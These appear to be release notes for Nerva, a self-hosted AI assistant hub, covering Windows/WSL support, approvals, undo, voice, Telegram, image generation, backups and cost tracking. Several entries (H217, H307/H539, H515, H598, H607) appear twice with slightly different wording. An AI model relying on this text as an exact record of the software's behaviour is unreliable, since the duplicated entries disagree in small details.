- **Commands do on Windows and under WSL what they say (H217).** On Windows `npm`, `npx` and other `.cmd` programs start by their short name, also when you installed them after Nerva started, and `bash` is the one of Git, never the one that opens WSL. Under WSL a name starts the program of your Linux, and a path copied from Windows (`C:\src\app`) finds its file, on both sides. Where a command cannot run as written, the answer says why and what to do. A Nerva that has no window of its own no longer opens one for a program it starts, nor after a restart. On Windows it trusts the certificates that Windows trusts, so a company network needs no setting. The browser under WSL also has the fonts of Windows.
- **See what works on Windows itself and in WSL 2, and try it on your own computer (H626).** The new page [Windows and WSL 2](docs/WINDOWS.md) has a table for both sides and says how to set each up: where the data belongs, how Nerva in the Linux reaches LM Studio or Ollama on Windows, how it keeps running, and the graphics card. `python scripts/host_matrix.py` tries each line of that table where you run it and names what is missing. `nerva doctor` warns when the data of a Nerva in WSL lies on a drive of Windows.
- **Commands do on Windows and under WSL what they say (H217).** On Windows `npm`, `npx` and other `.cmd` programs start by their short name, also when you installed them after Nerva started, and `bash` is the one of Git, never the one that opens WSL. Under WSL a name starts the program of your Linux, and a path copied from Windows (`C:\src\app`) finds its file, on both sides. Where a command cannot run as written, the answer says why and what to do. A Nerva that has no window of its own no longer opens one for a program it starts, nor after a restart. On Windows it trusts the certificates that Windows trusts, so a company's own certificate needs no setting. The browser under WSL also has the fonts of Windows.
- **Language servers on macOS and Windows too, each shut in (H055).** `nerva lsp install pyright` and the check of each edit now use what those systems bring; neither sandbox has been tried on such a computer yet. A server reads the project you trusted, writes only a folder of its own and has no internet, and where that cannot be had none starts. Before, they started only on Linux with `bubblewrap`. The servers from npm no longer need npm: Nerva downloads each file itself, takes only the exact ones it was tested with, and runs no install script. `nerva lsp definition FILE LINE COLUMN`, also under **Observe → Code intelligence**, finds where a name is defined.
- **The model reads where each new mistake of its edit is, and what it broke elsewhere (H564, H597).** With a language server on, a write and a patch both answer with places such as `shop.py:4:16-20`, and with the mistakes the edit caused in other files changed before. An edit that you approve after the turn has ended is no longer lost on the model: its next turn reads the mistakes. An editor connected with `nerva acp` can open each place. After an undo or a delete by Nerva, or a change of your own to one of the last twenty files it edited, the check is of the files as they are; before, the server went on with the old text. A language server that stops reading no longer holds an edit up for ever, and a patch no longer overwrites what you saved while it was being applied.
- **Review what changed in a git project, and take it all the way to a pull request, with an undo for each step (H186).** **Build → Code review** shows everything that is not committed, new files too, what a branch added, or what the last turn of an agent changed. Tick files to stage, unstage or discard them, commit, push and open a pull request on GitHub. Discarding, a commit, a push and a pull request wait for your yes, and are refused when anything changed since you looked. Each step stays on a list that says how far its undo goes. The page also lists the project's worktrees and the comments of the pull request.
- **Add a messenger that Nerva does not have, as a package (H091).** An extension can declare a messenger: the service it talks to, the keys it needs and how its messages count for the approvals. After the install card, your consent and the activation it is still off; `nerva channels enable` or **Connect → Channels** asks for the keys and turns it on. The package's code stays in the sealed container and never sees a key: Nerva makes each request, to that one address. Whoever writes there is a guest whom you let in first, and withdrawing the consent stops it at once. Nerva ships no such package. How to write one: `docs/EXTENSIONS.md`.
- A ZIP with a folder around the skill installs and loads. Before, it was placed where Nerva never read it, and the next try said that another skill was in the way. Installing the ZIP again repairs such a copy.
- A skill that you signed and then edited is listed under Pending Skills with the reason, as an approved one is. Before, the agents were no longer offered one without code, and nothing said so.
- A skill source whose card you declined or let expire can be added again at once. It no longer stands on the list as waiting.
- **Move in** and `nerva import` name an assistant whose folder is a link as found and not read, and say what to do. Before, they said that none is installed.
- An extension that you accept while the hub's signing key is missing says so and can be asked for again, instead of only `install_failed`.
- A settings write that names a setting Nerva does not have is refused with the name, and nothing of it is saved. Before, it was answered as if it had worked.
- **Start** on another hub waits when an update was just accepted there, so no second hub starts next to the one that restarts.
- After you edit a waiting skill of facts to rely on, Nerva no longer remarks that no step checks the result.
- **Undo everything one message changed, in the branch it changed it (H643).** `/rollback` lists the file changes of one message, or of one sub-agent's task, as one line beside the single changes, with the branch. Two git worktrees that are worked in at the same time each have a history of their own, and undoing in one leaves the other and your main folder alone; before, `/rollback` refused every change made in a worktree. A file you changed since is kept and named, also when you changed it between two steps of the same message.
- **Undo keeps working in a larger project (H011).** In a project of 1,000 files, every undo and every clearing of old checkpoints was refused after the sixth command that deletes or moves files (with `NERVA_TERMINAL_CHECKPOINTS=1`). A file that no command touched is now kept once, and when there is no room left the next command is refused with the way out. Undo also no longer ends at the 501st checkpoint, and `prune` works there too. `clear-legacy` says that it is obsolete and no longer files a request that does nothing.
- **Go from an empty Nerva to a first task in one window (H630).** The first-run window lists the models on this computer and lets you choose one, has it do a small task on a note that you can change, and shows its answer. The step counts as done only when a model's reply is saved. A model of Ollama that is not loaded no longer blocks the start: it loads with your first message. Below it you choose how much of Nerva is on and get the list of every setting that changed, and see each optional integration as not connected, with what it needs.
- **Set Nerva up over SSH, without a browser (H007).** `nerva setup` offers to start Nerva and asks in the terminal for a model (one on the computer, a download or a provider with your key), a Telegram bot, the tools, how much is on and when Nerva must ask first. Then the model does a small task, and a table shows what works and what each missing thing needs. `nerva setup model` does one part again, `--quick` asks only for what is missing, and `nerva setup check` prints the table for you or, with `--json`, for a script. Keys are typed without being shown.
- **See what each turn did and cost, for fourteen days and over a restart (H282).** `nerva traces list --by-cost` names the dearest turns with their agents, models and tokens, and `nerva traces export` or a button on **Home → Usage and cost** writes them as an OpenTelemetry file. You can also have a share of the turns sent to a collector you name; that is off as shipped, and your words go along, masked, only if you choose it.
- **Each model is told the form of edit that Nerva takes from it (H406).** GPT and Codex models are asked for a V4A patch, every other model for the old and the new text, and what they are told is what the editor accepts, also in a repository with uncommitted work. A patch that names a second file, or adds, deletes or renames one, is refused with the reason. Before, that part was left out in silence and the rest was applied to the one file.
- **A test that fails keeps the turn open (H405).** When a check of a project fails after Nerva changed its code, the model gets the turn back with the failure and repairs it, or says what still fails, instead of ending with "done". Another check that passes does not hide it. The line under the answer says when changed code was not checked. `/verify on-stop off` stops the first, `/verify on-stop on` also asks for a check when none ran. `/verify ledger` now also keeps checks in the background, checks that could not start, and checks that are not the project's own. A program of yours can hold the answer too: hook event `verify.before_stop`.
- **Choose where Nerva's own messages arrive, and see which job sent each one (H115).** A `/remind` typed in the app comes back to that chat when Telegram is not set up, and any job made in a chat can answer there. The morning brief and the evening retro can go to chats you named (`autonomy.brief_channels`). The audit log has a row for each attempt with the job, the run, the place and how it ended; `jobs.name_in_messages` writes the job's name under the message as well.
- **Start a chat in its own copy of the project, and come back to it (H474).** `nerva chat -w login --fetch "…"` or `/worktree new login --fetch` begins at the newest commit of the remote's main branch and names it; without `--fetch` the answer says how old the known one is. `/worktree use login` goes on there with whatever is not committed. One chat at a time has a copy, and `/new`, `/undo` and `/compress` take it along. When its folder is gone the chat says so, where before it went on in the project folder without a word. `/worktree remove login` removes one copy or says why not, also one with files that git ignores, once you have seen them.
- **A conversation or an agent that was set to a model of Ollama's cloud is held to your switches at each message.** With `llm.chat_cloud_models` turned off again, or with `NERVA_STRICT_LOCAL=1`, it went on sending your messages there. Now such a message is not sent and the reply says why. In a conversation set to one, Frigga and Ultron answer with the model on this computer.
- **An action that follows from your news, mail, calendar or a search the hub made for you asks first.** The hub took such a message for your own words alone. It now treats it like one in which the model opened a web page itself.
- The failure of one agent in a crew, a line in a room or the text of a note can no longer start or load a local model.
- Reasoning that a cloud model writes into its answer is not shown while the answer is written, nor kept. A reply of nothing else counts as no answer.
- When Claude or Gemini closes a stream before the first word, the reply names the failure.
- A picture or video answer made only of invisible characters is reported as no answer.
- When a load fails after other models were unloaded for it, **Local models** names them.
- While the model plans a card of the board by itself, other approved work goes on.
- **See what you can do on the pages and what in a terminal (H621).** [One page](docs/ADMIN_PARITY.md) lists every change that only the owner may make, with the command that does the same or why there is none, who may do what, and why Nerva needs no account at an outside service. Commands about chats, `nerva skills opt-out`, `nerva skills snapshot import` and `nerva security audit` now say which token is missing when the hub refuses them; before, they said only that it refused, or nothing.
- **Talk to Nerva from any page with one key, and end it with a word (H532).** Hold Ctrl+Shift+M (⌘⇧M on a Mac), speak and let go: what you said is sent once and answered. A short press starts listening, another ends it. Say only "stop", "gata" or "stop listening" and the conversation is over; "stop the backup" is still a question. Short tones say when to speak, that you were heard, that Nerva is still working and that it is over. The words, the key, the tones and the length of your pause are settings, and the hub's own microphone follows them too. A computer that cannot record now says what is missing and how to add it on that system.
- **A terminal in the app (H138, H185).** Under Build → Terminal, or with Ctrl+` on any page, you type a command, approve it in place and watch what it writes as it comes. It learns the size of the window, Ctrl+C reaches the program, and you can type into it when its request said so. Several terminals stand side by side as tabs, and each is still there after another page, a reload or a lost connection. Every line is one program and waits for your yes; there is no shell behind it.
- **Nerva can do more in the windows of your computer, and stays behind yours (H307, H539).** A plan can now press an allowed shortcut, scroll, drag one control onto another, double-click, right-click, set a slider and list the open windows. Name a window, and a step stays in it. A click, a text, a value and scrolling leave the front of the screen and your mouse alone; if a program comes forward by itself, the plan stops and says so. What does need the front or the mouse says so on the card.
- **Nerva can do more in the windows of your computer, and stays behind yours (H307, H539).** A plan can now press an allowed shortcut, scroll, drag one control onto another, double-click, right-click, set a slider and list the open windows. Name a window, and a step stays in it. A click, a text, a value and scrolling leave the front of the screen and your mouse alone; if that program comes forward by itself, the plan stops and says so. What does need the front or the mouse says so on the card.
- **Take the desktop from Nerva in the middle of a plan (H612).** **Take control of the desktop** under Build → Operator ends the step that is going on, lets go of the mouse button where it was pressed and keeps every plan away until you hand the desktop back, also after a restart. `python scripts/desktop_acceptance.py --grant` tries all of this on your screen, in two windows of its own.
- **Nerva in Docker is a whole installation now (H625).** `docker compose exec nerva nerva chat -i` opens the chat in the container, and every other `nerva` command works there too. Skills you add, your own texts for the agents and the key that opens your backups are kept in the volume; before, a skill or a text could not be saved, and the nightly backup failed unless you had set a key for it. The image no longer takes your `.env`, your data or the history of the checkout with it. The log has a limit, and a stop gives the hub time to finish. [One page](docs/CONTAINER.md) says how to use, back up, restore and update it.
- **Telegram, saved files and "forget me" work in a container and with the systemd unit for the computer.** Nerva wanted to put a lock beside its data folder, where neither may write, so Telegram did not start and pictures were not kept. For "forget me" with the unit, make the folder that [step 3](deploy/systemd/README.md#install) names now and copy the new unit.
- **Every way to run Nerva has its steps in one table (H573):** start, state, log, stop, restart, backup, restore while it runs and while it is stopped, update and removal, for systemd, launchd, the Task Scheduler, NSSM and the three compose files. [The page](docs/SERVICE_LIFECYCLE.md) also names the formats that are not supported.
- **`nerva desktop` starts the desktop app (H043).** It tells the app which Nerva folder to run, waits until the hub is ready and the window did not fail, and otherwise says what went wrong and where the log is. A second call brings the open app to the front. The uninstaller now also finds an AppImage named Nerva, and names the right package to remove on Linux.
- **Go from nothing to a Nerva that sees your screen, and have it proved (H044).** `nerva desktop setup` goes through what is missing, opens the right page of the Mac's System Settings, waits for your switch and then tries it: one look at the controls in sight and one picture, which are thrown away. `nerva desktop verify` and a button on **Build → Host readiness** do only the last part. A permission that is on but gives an empty picture no longer counts. On Linux with X11 a screenshot needs no extra library now.
- **A committee of models has one budget for an answer (H419).** Give a preset seconds, output tokens and dollars under Agents → Committees or with `nerva moa set … --max-seconds --max-output-tokens --max-cost`; its advisors and its writer share them. A cloud model that no longer fits is not asked, and the reply says so. The line under the reply shows what was used and is no longer cut off with many advisors, and who advised and who wrote stays with the reply when you open the chat again. New presets get 600 seconds and 65,536 output tokens; the ones you have keep no limit until you set one.
- When a chat cannot be deleted because a search file is damaged or a Qdrant does not answer, Nerva names the file or the service and says what to do. A Qdrant that never comes back can be given up with `nerva memory provider --gone HOST:PORT` or on the Memory page, and deletions stop waiting for it.
- A named profile has saved facts of its own. Before, it showed those of the default profile and could change them.
- `nerva sessions history` says which chats a continued chat goes on from, so that an export can take their older messages along.
- An old guest token in the owner's browser no longer puts the signed-in owner under the request limit. The page drops the token and reads with the owner's session.
- **Answers are written for the place where you read them (H388).** In the chat of the app the model is told what the page draws: headings, lists, tables and code, and no HTML, pictures or formulas that would show as raw text. For the microphone of the hub and the window at `/os/` it is asked for a few plain sentences that can be heard. With the board switched on, your own chat also tells it how a card is started, and that a card it made is not yet done. `llm.operating_guidance` switches each part off or sets your own text for `web`, `voice`, `cli` and `telegram`, and a value that would have switched all of it off without a word is refused with the reason.
- **The model knows how old a page is, and you can compare your search services (H607).** `web_extract` says when a page was read, how old a copy from the cache is, and which dates the page and its server state; `web_search` gives the date of a result when the service has one. A date that is not stated is "not known", never a guess. `python -m agents.core.web_benchmark --fixture` scores all six services on the same fixed pages for retrieval, freshness and refusal; `--live --yes` asks the ones you set up about public pages and names each page that none of them finds.
- **The model knows how old a page is, and you can compare your search services (H607).** `web_extract` says when a page was read, how old a copy from the cache is, and which dates the page and its server state; `web_search` gives the date of a result when the service has one. A date that nobody states is "not known": Nerva never guesses one. `python -m agents.core.web_benchmark --fixture` scores all six services on the same fixed pages for retrieval, freshness and refusal; `--live --yes` asks the ones you set up about public pages and names each page that none of them finds.
- **A daily limit is held only by what cost money.** A message that no model took, and an answer of Ollama beside LM Studio, counted as a call without a known price and stopped every paid model until the next day. They cost nothing and stop nothing now.
- **Start LM Studio or Ollama and ask again: it works at once.** A message that finds no model has Nerva look for one. It could take five minutes before.
- **Nerva says when your messages begin to go to a provider because no local model runs**, once in the conversation, with the setting that stops it. The label of that setting, `nerva config get llm.cloud_fallback --explain`, the privacy page and the field where you save a key say what a key alone sends, and which agents `never` does not hold.
- A new installation no longer asks for a second model that nobody downloaded, nor for an embedding model that is not there. Only your own question decides whether the slow model answers, not the words Nerva puts around it.
- An empty line such as `EXA_API_KEY=` in `.env` no longer stops you from saving that key.
- Model setup names every switch that a download needs. `nerva status` names the model of the server it names. The Agents page shows the model that answers now. **set default** in Local models says that it also fixes the server, and how to undo that.
- `nerva chat` with a question prints the hub's notices beside the answer (on stderr), and `nerva sessions search` and `branch` show the IDs of your own conversations.
- The privacy page names the one public file that Nerva fetches at its start, where from, and how to do without it.
- **Ask what Nerva would do with a command, before anything asks for it (H020).** `nerva approvals test "sudo sh -c 'cd app && cargo test'"` shows the commands it comes down to, each check and its answer, which of your rules covers it, or which rule you could ask for. Nothing runs and nothing is kept. When `nerva approvals suggest` looks for a rule in what you approved, `/usr/bin/git push`, `g''it push` and `git  push` now count as one command, for a yes and for a no.
- **Nerva asks you when your request can be read in two ways, instead of guessing (H316).** An agent that may use tools (`llm.tool_loop_enabled`, off as shipped) can put a question with choices to you in the app, in `nerva chat`, on Telegram and, new, aloud at the computer's own microphone, where your next words are the answer. The turn goes on with what you chose, or without it when you do not answer in time. This needs no setting of its own any more, also after an update. **Let an agent ask you a question in the chat** under **Settings → Channels** turns it off, without a restart. `/new` and `/undo` in Telegram work as they did before the update; whether they ask for a yes first is a setting of its own.
- **Your own script decides what a webhook's delivery becomes (H479).** Give a hook a small Python script under **transform**, or with `nerva webhook subscribe --transform FILE`. What it prints goes to the agent or the channel; when it prints nothing or `[SILENT]`, or fails, the delivery is dropped. It runs in a Docker container without network and without your files. When it could not run, the sender is told to try again.
- **Switch a skill or a group of tools for one agent, and see what it reaches (H204).** The Skills page has the tabs Skills and Tools. A row shows the tools behind it, the service that does the work, and for each agent whether it is offered in a turn and why not. Off counts at once, on waits for your approval, for every agent or for one. "Switch off the unused" shows the names first. In a terminal: `nerva skills off NAME --agent AGENT` and `nerva skills off --toolset web`. The page that issues capability tokens is now called Capability tokens.
- **Give a channel, a chat or a topic its own personality, skills and level of detail, and see what is in force there (H114).** Connect, Channels, **voice, skills and detail** lists every place with each value, where it comes from, and why a skill is not read. A skill set for a place goes with every message there. `quiet` sends the answer alone, whole and with nothing before it; `detailed` also names the tools, the skills and what was learned. `/platform show telegram` says the same in a chat.
- The model is told how an answer is read: on Nerva's own page tables and code blocks may be used, and what is said to the microphone of the hub itself is answered without Markdown, links or code.
- Installing or updating no longer leaves a made-up conversation, `install_smoke`, and its costs in your data. The check at the end of an install wrote them there, once per run; you can delete the conversation.
- **The check-up tells you how Nerva was installed and prints the commands that repair and update that copy (H623).** `python scripts/doctor.py` and Settings → Restart and update recognise a git checkout, an unpacked release archive, a container, the packaged app, Homebrew and winget. The check-up now also finds a Python environment that no longer starts and packages that are missing or damaged; before, it could call such an install healthy. Running the installer again makes a new environment when the old one is broken, for example after an upgrade of the system's Python, and keeps the old one beside it; an uninstall removes that one too. `INSTALL.bat --no-start` installs without a question, and `install.ps1` works in the PowerShell that comes with Windows, also as one line without a checkout.
- **Cancel a picture, see how one was made, and ask again after a failure (H598).** **Build → Images** has **Cancel this picture** while a request waits, is approved or is being made. A job in ComfyUI is ended and its picture is not kept; for a picture that a provider already has, the page says that it may still be charged. **How this was made**, also in the media gallery, shows the words, the service and model, the settings, the pictures it started from, and who approved it when. After a failure, **Ask again with the same settings** makes a new request that waits for your yes. A program or provider that could not be reached at all is no longer shown as an uncertain result. The page has a field for each setting that the chosen model takes, and [one page](docs/IMAGE_CONTROLS.md) lists them all.
- **Cancel a picture, see how one was made, and ask again after a failure (H598).** **Build → Images** has **Cancel this picture** while a request waits, is approved or is being made. A job in ComfyUI is ended and its picture is not kept; for a picture that a provider already has, the page says that it may still be charged. The chat that asked says that you cancelled it, and it is not counted as refused or failed. **How this was made**, also in the media gallery, shows the words, the service and model, the settings, the pictures it started from, and who approved it when. After a failure, **Ask again with the same settings** makes a new request that waits for your yes. A program or provider that could not be reached at all is no longer shown as an uncertain result. The page has a field for each setting that the chosen model takes, and [one page](docs/IMAGE_CONTROLS.md) lists them all.
- The hub's own notices are no longer counted as work. A service that stopped, its recovery and a log spike raised the number of accepted actions, the night work and WHILE YOU SLEPT on Today's receipt, and lowered the reject rate; so did an approved task that then refused or failed. Only a task that did its work counts now, and the receipt marks the others `not counted` or `failed`.
- **You see that a microphone is open, also with every Nerva window hidden or closed (H222).** The computer that Nerva runs on shows a small sign with a red dot in front of all windows while Nerva listens, waits for its wake word, or a page there has the microphone. A browser tab says it in its title. The voice settings say when no sign can be shown and why, and `voice.mic_cue` turns it off. The sign stays while Nerva answers, since the wake-word listener keeps the microphone then.
- **Uninstall Nerva from inside the app (H174).** Settings → Restart and update → Uninstall lists every file and folder that would go, with its size, and what stays. Choose the desktop app only, Nerva without your data, or Nerva with your data, type the name shown and accept the card under Decisions: Nerva stops, exactly that list is removed, and a receipt beside your data folder says what went. An encrypted copy is made before data is erased; if that fails, nothing is removed.
- **List every request that used your Nous Portal account.** The page and `nerva portal usage` showed the newest 100. **show older** on the page, and the command that the list in the terminal ends with, go on from there to the first request of the period.
- A request filed over the API as one tool with another tool inside runs neither. Before, the tool inside ran, and a kind that sounds harmless (`toolrpc.note`) let it run without asking you.
- "Open pull requests", "closed issues" and "write an email to Ana" find the tool that lists or sends them, also among hundreds of tools of connected servers.
- **A sub-agent's command stays in its own copy of the project (H402).** With `autonomy.subagent_worktrees` on, the card of a command that a sub-agent asks for names its copy and the branch, on every surface that can approve it. The command runs there and can write nothing else on this computer; it has no network and cannot commit. A copy that is gone or was made again since the card runs nothing. This needs Linux with bubblewrap; elsewhere such a sub-agent has no terminal. The copies can now be made while the Action Kernel is on, too.
- **A picture made on this computer no longer fights the chat model for the graphics card (H515).** Nerva waits until no local model is answering, unloads the models that LM Studio and Ollama hold, makes the picture, has ComfyUI free its memory and loads the models again as they were, also after an error, a stop or a hub that was ended in between. A question asked meanwhile waits and says how long it waited. **Build → Images** says what became of the model. The switch is `llm.gpu_handoff`; turn it off when your card holds both.
- **A picture made on this computer no longer fights the chat model for the graphics card (H515).** Nerva waits until no local model is answering, unloads the models that LM Studio and Ollama hold, makes the picture, has ComfyUI free its memory and loads the models again with the context they had, also after an error, a stop or a hub that was ended in between. A question asked meanwhile waits and says how long it waited. **Build → Images** says what became of the model. The switch is `llm.gpu_handoff`; turn it off when your card holds both.
- **Check your picture setup with one command (H312).** `python scripts/media_acceptance.py` asks your hub for a picture and a change of it, waits for your yes to each, checks the files that come back and leaves a receipt; `--provider` and `--video` add one paid picture or video, each on a card of its own. A program can also order a video from the hub now (`POST /api/media/generate` with `kind: "video"`); it got a card that made nothing before.
- **Nerva says that it has no answer instead of "Done, sir."** When the model said nothing, a message to a specialist or to several agents was answered as if something had been done. What Jarvis did say is kept when the other agents were silent.
- **No word in a message sends it to the search service any more.** With the tools off nothing is searched. With them on, only the question itself is sent ("Find the height of the Eiffel tower" asks for "the height of the Eiffel tower"), under the same switches as the tool `web_search`, and a line beside the answer says what was searched. The weather service gets the place alone, not the rest of the sentence.
- "Check my security logs for a strange login" and other ordinary sentences that begin with a command word of a built-in skill go to an agent now. "check ollama" and "cpu usage" work as before.
- `nerva skills verify` says that there is nothing to verify for a skill that is only a page of instructions, and no longer that it failed.
- The two settings of drafted skills have an effect: Nerva writes no skill by itself while the first is off, or once it holds as many of its own as the second allows.
- Obsidian notes with aliases or cssclasses on lines of their own, or with a title such as `Dinner (2024)` or `Salt & pepper`, are read. `/os/` names the notes that still cannot be read, up to 50; one whose header speaks of privacy is only counted.
- **Settings → Files** says what to do when it has no folder to show.
- The setup page of Nerva Workspace opens in the language your browser asks for.
- `nerva mcp install` and the app say that remote servers are switched off, and how to switch them on, before they ask you to start one.
- The page of companions says that its three drawing sets are the same built-in drawing. Gmail is no longer said to write drafts. `nerva kanban --help` speaks of Nerva, and the desktop check names the library that Linux needs.
- **One Command center for sessions, system, usage and maintenance (H190).** Home → Command center has the four as tabs, and a link or Back returns to the one you were on. Maintenance lists the support bundle, backups, the skill curator and the tools for memory and data; each says what it does, whether it can be undone and what it asks of you before you press it. With the Action Kernel on, an emergency stop now also refuses "forget me", a reset of the long-term memory, closing the open conversations and a rebuild of the code index.
- Clearing the session memory (`POST /api/admin/memory/clear`) keeps every saved conversation. Before, the next message in a chat that was open was saved over the whole of it. The clear leaves a row in the audit log. A refused "forget me" says why.
- **Stop one answer on Telegram, or take it back (H683).** `/cancel` ends the answer that is being written and nothing else: until now only `/stop` did, with the emergency stop. Reply to an answer with `/delete` and all its messages go from the chat, up to 48 hours later. Somebody you let in may do both only with answers to their own messages, once you allow it. A message you send while another is being answered is marked with 👀 when it arrives, not when its turn comes, and an answer stopped while it was being shown no longer ends in the middle without a word.
- **A Telegram message is not lost when Nerva stops, and an old order does not run late (H116).** What you wrote behind an answer that was still being written is answered after the restart, once; it used to disappear without a word. A line that dropped again while Nerva was catching up lost messages too, and one that could not be read took the ones after it along. "Start over", or any other text you chose to start a new conversation, typed or spoken while Nerva was off, no longer puts your conversation away, nor does `@your_bot /new` in a group: you are told to send it again.
- **See the page that Nerva's browser has open, beside the chat (H308, H541).** Press **Preview** on the Conversation page: a picture of the page after the last approved step, its words, and the controls to open a page, click, type, scroll, pause and close. Each step is a card you approve, and looking changes nothing on the page. A site that is not on your list is refused before there is a card, with the list.
- **Pictures, sounds and videos open in Settings → Files, and a file can stay beside the chat (H216).** The preview comes back by itself after a restart of Nerva and follows a file that changes. When a restart closed a page of the browser, it says so and offers to open it again with one card.
- **Nerva can tell your other programs what happened (H409).** Under **Connect → Webhooks** you register an address and choose events, such as a finished answer or tool; each arrives there as a signed message with names, states and ids, never what was said. A receiver that is down is tried again up to five times, also after a restart, and the emergency stop holds everything back. In a terminal: `nerva webhook outbound add`. With no address registered nothing is sent.
- **What you say over an answer is your next question (H611).** Talking over Nerva now also stops the answer it is still writing, on the page and on the hub's own loudspeaker, and your words are heard from the beginning. Under Voice settings…, BARGE-IN you can have it only be quiet and write to the end, or switch it off; `voice.talk_over` says the same for the hub's own loudspeaker. On the hub's own loudspeaker Nerva saying "Jarvis" no longer wakes itself, and a recording of four words or more that holds only what it was saying is thrown away.
- **Talk over Nerva and it stops reading (H527).** This is on now. Nerva compares what the microphone hears with what it is saying, so its own voice from the loudspeaker does not interrupt it, and Voice settings… shows how soon the last answer was heard and how loud its voice comes back. Before, it was off, and with loudspeakers it could interrupt itself. The hub's own microphone and loudspeaker do the same, begin to speak while the answer is still being written, and no longer say each answer twice.
- **Add a page made by somebody else, without letting it into Nerva (H211).** **Build → UI plugins** reads a plugin from a GitHub repository or a folder and shows you every file, what it asks for and what an update changes. It is installed when you approve its card, and runs only while you have it open, in a frame that cannot reach your hub, the rest of the page or the internet. You can take away each thing it may do, turn it off or remove it at any time. How to write one: `docs/developer/ui-plugins.md`.
- **Find any command or skill from Telegram by its name (H682).** Type the bot's name and a word in any chat, `@your_bot plan migrate auth`, and Telegram lists everything you may use that fits, also the skills its menu of 100 has no room for; what you typed after the first word stays as it is. A guest you let in finds only their own commands, anybody else an empty list. Switch it on once with `/setinline` at @BotFather and connect the bot again. `/commands <words>` searches the same list without it.
- **Ask for a voice note and you get a sound file (H524).** It stands in the answer, on Telegram as a sound message and in the desktop chat as a player. A voice of this computer makes it at once; any other waits for your approval, on a card that shows the whole text, the voice and who gets the text. A new installation speaks with a voice of this computer when one is installed (the voice `auto`), one that has a voice keeps it, and a speech server with the OpenAI API can be chosen as the voice `openai`. The model's tools have to be on (**Settings → LLM → Agent tool loop**).
- With the Action Kernel on, a remote room member, another agent or a webhook that asks for the same thing more than ten times in a minute is refused alone. Before, it opened the loop breaker, and your own requests were refused too until you reset it. The card of an OpenRouter picture names the provider limits you approve with it.
- A key you revoke while a vault hangs is dropped within seconds, however often you press the button that asks the sources again. More ways of handing a passphrase of words to a program are masked on approval cards and in the log, and the look at a skill before you install it also finds commands the terminal never runs, such as `shutdown`.
- **A page never has a gap where a translation is missing (H136).** The text is shown in English there, on every page and in Nerva Workspace, and the rest stays in your language. The button that saves a reply to the artifacts, and what to do when Nous Portal refuses your sign-in, are now in Romanian too.
- The nightly backup removes only copies that it made itself. A backup made by hand, one taken before an update or a restore, and an uploaded one stay until you delete them, and so do nightly copies from before this change. The settings **Nightly local backup** and **Backups to keep** had no effect and now have.
- Making or checking a backup names what it does not hold: skills you added, your own texts for the agents and the `.env` beside the data folder. A restore says when it left out the stored keys and hooks, and how to bring them over.
- An approved desktop plan ends at the first step that did not succeed. Before, a text could still be typed after a failed click.
- A tool call that lacks an argument, or has one that the tool does not know, is refused before you are asked to approve it.
- A request to change a file says that the old file is kept, and which switches a restore still needs on your hub.
- One request to restart Ollama waits for you at a time, not one more after each start, and none where Ollama is not installed or not used. The request goes away when Ollama answers again.
- The emergency stop and **Stop all agents** each say when the other is on, and how it is lifted.
- The start of a worker of the board can be approved in a chat with `/approve`. A card that holds a key still cannot.
- The request card in Telegram is in the language you chose in the app. It was always in Romanian.
- **Ctrl K finds your sessions, projects and skills (H189).** They are in one list with the pages, best match first. Type words of a title in any order, or paste a session ID, and press Enter to open it. Old and archived sessions are found too, and a line says so when something could not be searched.
- **An answer that runs out of time or model turns still answers (H416).** It is asked to finish while there is time left, then gets one last word without tools, and says that it stopped and why. If the model writes nothing, the reply lists the tools that ran and how each ended. It was one fixed sentence before, or only `timeout`. A tool that hangs near the end no longer takes the whole answer with it, and your time to approve something is not counted.
- **See and limit what one answer may spend (H286).** Usage and cost → Limits of one answer, or `nerva limits`, shows the time, model turns, money, tries and sub-agents of an answer as they are held now. The new setting `llm.turn_cost_cap_usd` limits what one answer may cost in the cloud. A sub-agent that hangs is stopped before the answer that waits for it runs out, and the reason names the limit and how long it was silent.
- On a Mac, the timer that starts Nerva for its next scheduled job is kept when the time changes shortly after it was set. macOS was still ending the timer of the earlier time and took the new one out with it.
- **You can name the folders of documents that Nerva reads.** Memory → Local documents has a form for it now: a name, the full path of a folder on the hub's computer, and **index**. The page asked for a setting that nobody could store. A folder that holds Nerva's own data is refused, and so is a file that a link brings in from outside the folder.
- **See what a reply did, and go back to a message (H194).** Under a reply, desktop Chat lists its tool calls, the model's thinking and the approvals it asked for, in order, also when you open the chat again; a waiting approval is decided there with the docket's own signature. **Edit and send again** at your message, or **Answer again** under a reply, goes on in a copy, and the first version stays saved. The thinking is kept on the hub for you alone; `channels.keep_model_thinking` turns that off.
- Thirty-one settings that the hub reads could not be set: the hub dropped the write and answered that all was well. Each has its place in Settings and in `nerva config set` now, among them the channels that may get a request for your decision while you are away (`autonomy.escalation_channels`), one conversation for the app and your direct chats (`memory.cross_channel_sessions`), and how many sub-agents may run at once (`autonomy.max_subagents`).
- The switch **Nightly local backup** and the number **Backups to keep** in Settings reach the nightly backup. It read two other names, so it always ran and always kept seven.
- Settings that the hub refuses say which value is wrong and what it expects. The page said only `invalid settings`.
- With the Action Kernel on, a card you approve late or edit no longer counts as an action around it: the kernel is asked about the exact request again at your yes. With `JARVIS_TASK_MEDIATION=enforce` a card older than 24 hours ends as expired instead of quarantined, and the refused answer says that it expired, or that an edit needs a new request.
- The guides name each page of the app by the place it has now (**Connect → Integrations**, **Settings → Provider check**), not by the old Console groups. The guide to pictures lists all seven services with the key each needs, and the guide to web search says that a key alone sends nothing to Exa, Brave or Parallel.
- **How far off a token estimate is (H048).** The Context meter, `/context` and `nerva prompt-size` put Nerva's estimate beside the count the model's provider sent back for the same request, and say how much the two differed over the last requests to that model. Without such a count they say that it is not known.
- **See how often each tool fails, and whether the measuring itself works (H047).** Usage and cost → Insights, `nerva insights` and `/insights` show for the last days how many tool calls failed, which tools, why and on which day; the counts outlast a restart. `nerva insights` lists the days too. `nerva monitoring status` says of each record the figures are read from whether it is being kept and what to do when it is not.
- **Tokens and cost by period, with what they rest on (H143).** Usage and cost → Insights has a row for each day and each model, sortable, with a chart of each day's tokens by where the model ran. It says how many token counts are the provider's own and how many are estimates, which calls have no price or were never measured, which days have no record, and how much the cloud requests no provider confirmed can add. Changing the period no longer shows the old figures under the new name while they load.
